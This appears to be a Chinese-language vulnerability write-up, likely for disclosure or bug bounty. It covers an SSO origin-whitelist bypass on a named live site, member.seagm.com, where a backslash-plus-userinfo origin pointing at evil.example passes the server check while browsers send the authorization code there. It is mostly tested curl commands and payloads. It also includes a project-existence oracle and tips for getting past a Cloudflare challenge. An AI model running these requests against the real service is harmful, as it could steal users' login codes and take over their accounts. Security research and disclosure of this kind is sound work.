# SSO `/sso/<project>/authorize` origin 白名单解析差异（反斜杠 + userinfo）

## 一句话
服务端用「URL 解析后的 host 严格等于白名单条目」判 `origin`，浏览器用 WHATWG 解析；`https://<攻击者>\@<白名单域>/cb` 在服务端 host = `<白名单域>`（放行），在浏览器 host = `<攻击者>`（落地）。未净化的 origin 被原样回填进登录表单 action、全部 `/sns/<p>/login?origin=` 和重置密码链接，授权码 / 跳转因此可指向验证者域。

## 原理：两套解析器
```
origin = https://<attacker>\@<allowed-host>/cb      (线上形态：%5C%40)

服务端 (PHP parse_url 式)：
    userinfo = "<attacker>\"      ← 反斜杠被当作 userinfo 的普通字符
    host     = "<allowed-host>"   ← 与白名单严格相等 → 放行
浏览器 (WHATWG)：
    authority 在 "\" 处终止 → host = "<attacker>"
    pathname  = "/@<allowed-host>/cb"     ← 无害尾巴，视觉上像品牌域
```

## 复现（已实测）
```bash
H='https://member.seagm.com'; P=kaleoz; SSTR='dfcde8e9ee997719'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 阳性基线（白名单内）
curl -sS --noproxy '*' -D - -o /dev/null -H "User-Agent: $UA" \
  "$H/sso/$P/authorize?sstr=$SSTR&origin=https%3A%2F%2Fmember.kaleoz.com%2Fcallback%2Fseagm-auth"
#   → HTTP/2 200 ; Set-Cookie: seagm_store_id=...; domain=.seagm.com

# 1) 阴性对照（站外）
curl -sS --noproxy '*' -D - -o /dev/null -H "User-Agent: $UA" \
  "$H/sso/$P/authorize?sstr=$SSTR&origin=https%3A%2F%2Fevil.example%2Fcb"
#   → HTTP/2 302 ; location: https://www.seagm.com/

# 2) 绕过
curl -sS --noproxy '*' -D /tmp/h -o /tmp/b -H "User-Agent: $UA" \
  "$H/sso/$P/authorize?sstr=$SSTR&origin=https%3A%2F%2Fevil.example%5C%40member.kaleoz.com%2Fcb"
#   → HTTP/2 200 ; 正文中（原样回填，未净化）：
#     action="/sso/login/do?origin=https%3A%2F%2Fevil.example%5C%40member.kaleoz.com%2Fcb"
#     /sns/google/login?origin=https%3A%2F%2Fevil.example%5C%40member.kaleoz.com%2Fcb%3Fcode%3D<base64url>%26sstr%3D<SSTR>
#     同样出现在 facebook/discord/x/steam/vk/twitch/twitter/qq/wechat/tiktok 的 /sns/<p>/login
#     以及 /sso/reset/password/reset 链接
```

浏览器语义（本地 node，不发外网）：
```bash
node -e 'const u=new URL("https://evil.example\\@member.kaleoz.com/cb?code=ABC&sstr=XYZ");console.log(u.host,u.pathname,u.search)'
# evil.example /@member.kaleoz.com/cb ?code=ABC&sstr=XYZ
```
⇒ 若浏览器按回填地址跳转，`code` 与 `sstr` 会被发到 `evil.example`。

## 白名单口径（实测排除矩阵）
放行：反斜杠+userinfo（唯一绕过）；`member.kaleoz.com` 精确命中；`:443` / `:8443`；`http`；`//host`；带 path+query。
拒绝（302 → 品牌首页）：纯站外；suffix `member.kaleoz.com.evil.example`；prefix `evil-member...`；子域 `x.member.kaleoz.com`；全大写；尾点；编码点；`member.kaleoz.com@evil.example`；host-in-path；`javascript:`。
结论：判据是「解析后 host **严格等于**白名单条目、大小写敏感、忽略端口、不限 scheme」。

## project / sstr 特性
- `project` 存在性 oracle：`kaleoz` → 200；`seagm`/`www`/`member`/`pay`/`mini`/`mch`/`agent`/`seller`/`app`/`goldmachine`/`store`/`zzq9k2m4` → 302 `https://member.seagm.com/page/404`。
- `sstr`：可缺省（仍 200）；特殊/超长串 200 但做 HTML 实体编码；同一值复用约 20 发全部 200 ⇒ 非一次性、不校验、原样透传给回调。
- 每次渲染都会生成新的 `?code=<base64url>&sstr=…`，因此风险点是「受害者在新生成的登录页完成登录后」。

## 判据 / 不成立的情况
- 成立：200 + 正文 `action=` / `/sns/<p>/login?origin=` 中 `%5C%40` 形态原样存在，且 node/浏览器解析 host = 验证者域。
- 不成立：站外 origin 也 200（= 全放行，不是解析差异）；`\` 被服务端规范化为 `/` 或直接 400/403；回填时做了 URL 再编码（会变成 `%255C`，浏览器也不再截断）。

## 失败常见原因
1. 有系统代理/TUN 未加 `--noproxy '*'` → 拿到边缘/登录页，假阴性。
2. 提前把 `%5C%40` 解码成 `\@`，被客户端或中间层归一化掉。
3. 换了未登记的 project → 302 `/page/404`，被误读成「origin 被拒」；三步必须同一 project。
4. 只在 POST `/sso/login/do` 复测：该处 JSON `redirect` 会被净化为品牌首页，缺陷只在 GET 侧回填。
5. CF Managed Challenge 裸路径 403（`cf-mitigated: challenge`）→ 真实浏览器过盾带 cf_clearance（同 IP+UA），或走 acme 前缀穿越。

## 影响边界
已观测：白名单绕过 + 未净化回填。未端到端复现：受害者完成登录后 code/跳转真正抵达验证者域（`/sns/google/callback` 连续 TLS 重置属 blocked；对端 code 兑换按范围未测）。同型 WHATWG 行为在 `/sso/logout` 已用真 Chromium 复现（本地监听收到 `HOST=<可控域> PATH=/@<品牌域>/`），可交叉印证。
